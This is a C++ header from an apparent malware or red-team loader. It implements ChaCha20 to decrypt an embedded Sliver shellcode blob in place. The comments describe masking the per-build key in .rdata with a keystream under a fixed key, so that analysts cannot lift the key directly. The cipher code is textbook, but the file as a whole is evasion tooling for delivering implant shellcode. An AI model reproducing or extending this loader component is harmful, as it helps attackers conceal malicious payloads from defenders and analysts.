#pragma once

// payload_crypto.h - ChaCha20 (RFC 8439) for the payload blob.
//
// One primitive, inline, no crypto API imports: the sliver shellcode blob is
// decrypted in place with a per-build stream key. What sits in .rdata is
// never the stream key itself - it is nonce || (stream key XOR mask), where
// the mask is a ChaCha20 keystream over the nonce under a fixed public key.
// Recovering the stream key means reimplementing this derivation, not reading
// an array.

#include <cstddef>
#include <cstdint>
#include <cstring>

namespace rbh_crypto {

constexpr size_t kKeyBytes = 32;
constexpr size_t kNonceBytes = 12;
constexpr size_t kBlockBytes = 64;

// Mask key for the embedded key material. Public by construction - it only
// raises the cost of lifting the stream key straight out of .rdata.
constexpr uint8_t kMaskKey[kKeyBytes] = {
    0x0d, 0xc7, 0x53, 0x45, 0x2c, 0x06, 0x75, 0xda,
    0xd3, 0xf3, 0xf9, 0xee, 0x2a, 0xd1, 0x5c, 0xbd,
    0x6e, 0x03, 0xc2, 0x6f, 0xf8, 0x05, 0xd1, 0x58,
    0x08, 0xe5, 0xbb, 0x9f, 0x32, 0xb3, 0x9a, 0x3d,
};

// Volatile stores so the compiler cannot elide the wipe of key material.
inline void Wipe(void* data, size_t size) {
    volatile uint8_t* cursor = static_cast<volatile uint8_t*>(data);
    while (size--) *cursor++ = 0;
}

inline uint32_t Rotl32(uint32_t value, int count) {
    return (value << count) | (value >> (32 - count));
}

inline uint32_t Load32(const uint8_t* source) {
    uint32_t value = 0;
    std::memcpy(&value, source, sizeof(value));
    return value;
}

inline void Store32(uint8_t* destination, uint32_t value) {
    std::memcpy(destination, &value, sizeof(value));
}

inline void QuarterRound(uint32_t& a, uint32_t& b, uint32_t& c, uint32_t& d) {
    a += b; d ^= a; d = Rotl32(d, 16);
    c += d; b ^= c; b = Rotl32(b, 12);
    a += b; d ^= a; d = Rotl32(d, 8);
    c += d; b ^= c; b = Rotl32(b, 7);
}

inline void Block(uint8_t out[kBlockBytes], const uint32_t input[16]) {
    uint32_t x[16];
    std::memcpy(x, input, sizeof(x));
    for (int round = 0; round < 10; ++round) {
        QuarterRound(x[0], x[4], x[8], x[12]);
        QuarterRound(x[1], x[5], x[9], x[13]);
        QuarterRound(x[2], x[6], x[10], x[14]);
        QuarterRound(x[3], x[7], x[11], x[15]);
        QuarterRound(x[0], x[5], x[10], x[15]);
        QuarterRound(x[1], x[6], x[11], x[12]);
        QuarterRound(x[2], x[7], x[8], x[13]);
        QuarterRound(x[3], x[4], x[9], x[14]);
    }
    for (size_t i = 0; i < 16; ++i) Store32(out + i * 4, x[i] + input[i]);
}

inline void InitState(uint32_t state[16], const uint8_t key[kKeyBytes],
                      const uint8_t nonce[kNonceBytes], uint32_t counter) {
    state[0] = 0x61707865;  // "expa"
    state[1] = 0x3320646e;  // "nd 3"
    state[2] = 0x79622d32;  // "2-by"
    state[3] = 0x6b206574;  // "te k"
    for (size_t i = 0; i < 8; ++i) state[4 + i] = Load32(key + i * 4);
    state[12] = counter;
    state[13] = Load32(nonce);
    state[14] = Load32(nonce + 4);
    state[15] = Load32(nonce + 8);
}

// XORs the ChaCha20 keystream over data in place (encrypt == decrypt).
inline void Crypt(uint8_t* data, size_t size, const uint8_t key[kKeyBytes],
                  const uint8_t nonce[kNonceBytes]) {
    uint32_t state[16];
    uint8_t keystream[kBlockBytes];
    uint32_t counter = 0;
    size_t offset = 0;
    while (offset < size) {
        InitState(state, key, nonce, counter++);
        Block(keystream, state);
        const size_t remaining = size - offset;
        const size_t chunk = remaining < kBlockBytes ? remaining : kBlockBytes;
        for (size_t i = 0; i < chunk; ++i) data[offset + i] ^= keystream[i];
        offset += chunk;
    }
    Wipe(keystream, sizeof(keystream));
    Wipe(state, sizeof(state));
}

// First 32 bytes of the keystream over the nonce under the fixed mask key.
inline void DeriveKeyMask(uint8_t out[kKeyBytes], const uint8_t nonce[kNonceBytes]) {
    uint32_t state[16];
    uint8_t block[kBlockBytes];
    InitState(state, kMaskKey, nonce, 0);
    Block(block, state);
    std::memcpy(out, block, kKeyBytes);
    Wipe(block, sizeof(block));
    Wipe(state, sizeof(state));
}

}  // namespace rbh_crypto
